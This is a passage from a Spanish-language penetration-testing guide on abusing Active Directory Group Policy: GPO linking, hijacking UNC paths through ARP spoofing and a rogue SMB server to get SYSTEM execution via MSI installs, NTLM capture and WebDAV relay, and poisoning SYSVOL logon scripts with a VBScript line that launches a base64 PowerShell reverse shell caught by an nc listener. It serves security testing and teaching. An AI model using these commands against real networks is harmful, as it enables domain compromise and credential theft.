python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Secuestro de UNC en instalación de software -> SYSTEM

Si la GPO vinculada implementa un MSI desde una ruta UNC, el cliente lo descargará durante el **inicio del equipo** y lo instalará como **`NT AUTHORITY\SYSTEM`**. Al suplantar el host referenciado y servir un MSI malicioso con la **misma ruta/nombre de recurso compartido**, puedes convertir `WriteGPLink` en ejecución de código como SYSTEM **sin modificar SYSVOL**.

Restricciones importantes:

- **El momento importa**: el nuevo vínculo se detecta al actualizarse la política (normalmente cada ~90 minutos), pero la **instalación de software** suele activarse al **reiniciar**.
- Windows Installer suele realizar el seguimiento de la implementación mediante el **`ProductCode`** del paquete. Si el producto ya está instalado, es posible que se omita la implementación.
- Para evitar que el instalador lo rechace, modifica el MSI malicioso para que su **`ProductCode`** y su **`PackageCode`** coincidan con los del paquete legítimo que espera la GPO.
- Es posible que queden archivos de anuncio `.aas` antiguos en `SYSVOL`, así que valida que la implementación siga pareciendo activa antes de confiar en ella.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Secuestro de UNC de asignación de unidades -> captura NTLM / retransmisión WebDAV

Las asignaciones de unidades de GPP en `Drives.xml` hacen que los usuarios se autentiquen en la ruta UNC configurada durante el inicio de sesión o al volver a conectarse. Si suplantas el host referenciado, puedes capturar **NetNTLMv2**. Si se provoca deliberadamente un fallo de SMB, Windows puede volver a intentarlo mediante **WebDAV**, enviando **NTLM sobre HTTP**, que es mucho más flexible para retransmisiones a **LDAP(S)**, **AD CS** o **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Secuestro de scripts de inicio de sesión/inicio mediante UNC

El mismo patrón se aplica a los scripts alojados en UNC que se encuentren en `SYSVOL`:

- Los **scripts de inicio de sesión** suelen ejecutarse en el contexto del **usuario** .
- Los **scripts de inicio** suelen ejecutarse en el contexto de **equipo / SYSTEM** .

Si la ruta del script apunta a un nombre de host suplantable, redirige el host UNC y sirve contenido de reemplazo para el script desde la ubicación esperada.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Envenenamiento de scripts de inicio de sesión de SYSVOL/NETLOGON

Las rutas con permisos de escritura bajo `\\<dc>\SYSVOL\<domain>\scripts\` o `\\<dc>\NETLOGON\` permiten manipular los scripts de inicio de sesión que se ejecutan cuando el usuario inicia sesión mediante GPO. Esto permite ejecutar código en el contexto de seguridad de los usuarios que inician sesión.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Localizar scripts de inicio de sesión
- Inspecciona los atributos del usuario para encontrar un script de inicio de sesión configurado:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Recorre los recursos compartidos del dominio para encontrar accesos directos o referencias a scripts:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Analiza los archivos `.lnk` para resolver los destinos que apuntan a SYSVOL/NETLOGON (un truco útil para DFIR y para atacantes sin acceso directo a GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound muestra el atributo de script de inicio de sesión `scriptPath` del objeto de usuario cuando está presente. Los scripts de inicio de sesión configurados mediante GPO son una referencia de directiva independiente; inspecciona también la GPO aplicable.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Validar el acceso de escritura (no confíes en los listados de recursos compartidos)
Las herramientas automatizadas pueden mostrar SYSVOL/NETLOGON como de solo lectura aunque el archivo específico tenga una ACL NTFS distinta. Empieza por inspeccionar en modo de solo lectura ese archivo y su directorio principal; las ACE Allow coincidentes siguen siendo candidatas, ya que también importan el acceso efectivo a SMB y NTFS, las ACE Deny y el token actual:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Una prueba de escritura autorizada debe dirigirse a un destino específico y ser reversible, con una copia de seguridad del script original y su restauración. No sobrescribas un script de inicio de sesión funcional solo para probar el acceso; una escritura correcta puede ejecutarse cuando el siguiente usuario inicie sesión.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Envenenar un script de inicio de sesión VBScript para lograr RCE
Añade un comando que inicie un shell inverso de PowerShell (genéralo en revshells.com) y conserva la lógica original para evitar interrumpir las funciones empresariales:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Escucha en tu host y espera al siguiente inicio de sesión interactivo:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- La ejecución se produce con el token del usuario que inicia sesión (no SYSTEM). El ámbito es el vínculo de GPO (OU, sitio, dominio) que aplica ese script.
- Al terminar, restaura el contenido y las marcas de tiempo originales.


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Abuso de ACL/ACE de Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Cuentas privilegiadas y privilegios de token](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – La actualización de rutas de ataque de ACL](https://wald0.com/?p=112)
- [4] [Enumeración de ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Escalada de privilegios con ACL en Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Detección de privilegios y cuentas privilegiadas de Active Directory](https://adsecurity.org/?p=3658)
- [7] [Constructor ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD: operaciones de atributos de AD/UAC desde Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba: net rpc (pertenencia a grupos)](https://www.samba.org/)
- [10] [HTB Puppy: abuso de ACL de AD, descifrado de Argon2 de KeePassXC y descifrado de DPAPI para obtener acceso de administrador del DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec: recorrer la red mediante ARP y descubrir: secuestro de rutas UNC de GPO para ejecutar código y retransmitir NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: explotación de GPO de Active Directory mediante retransmisión NTLM y más](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [¿La OU se está riendo? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: explotación de vectores de ataque de ACL en unidades organizativas ocultas de Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulación de servicios legítimos de Active Directory en la red: el caso de la explotación de GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [GPOddity de Synacktiv](https://github.com/synacktiv/GPOddity)
- [17] [OUned de Synacktiv](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules: movimiento entre OU y abuso de ACL heredadas](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [¿Filtro SID como límite de seguridad entre dominios? (Parte 4): ataque a GPO en el sitio](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Sitio invisible: enumeración y ataque a sitios de Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [Puerta trasera de directivas de grupo](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Ámbito de las directivas de grupo en Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
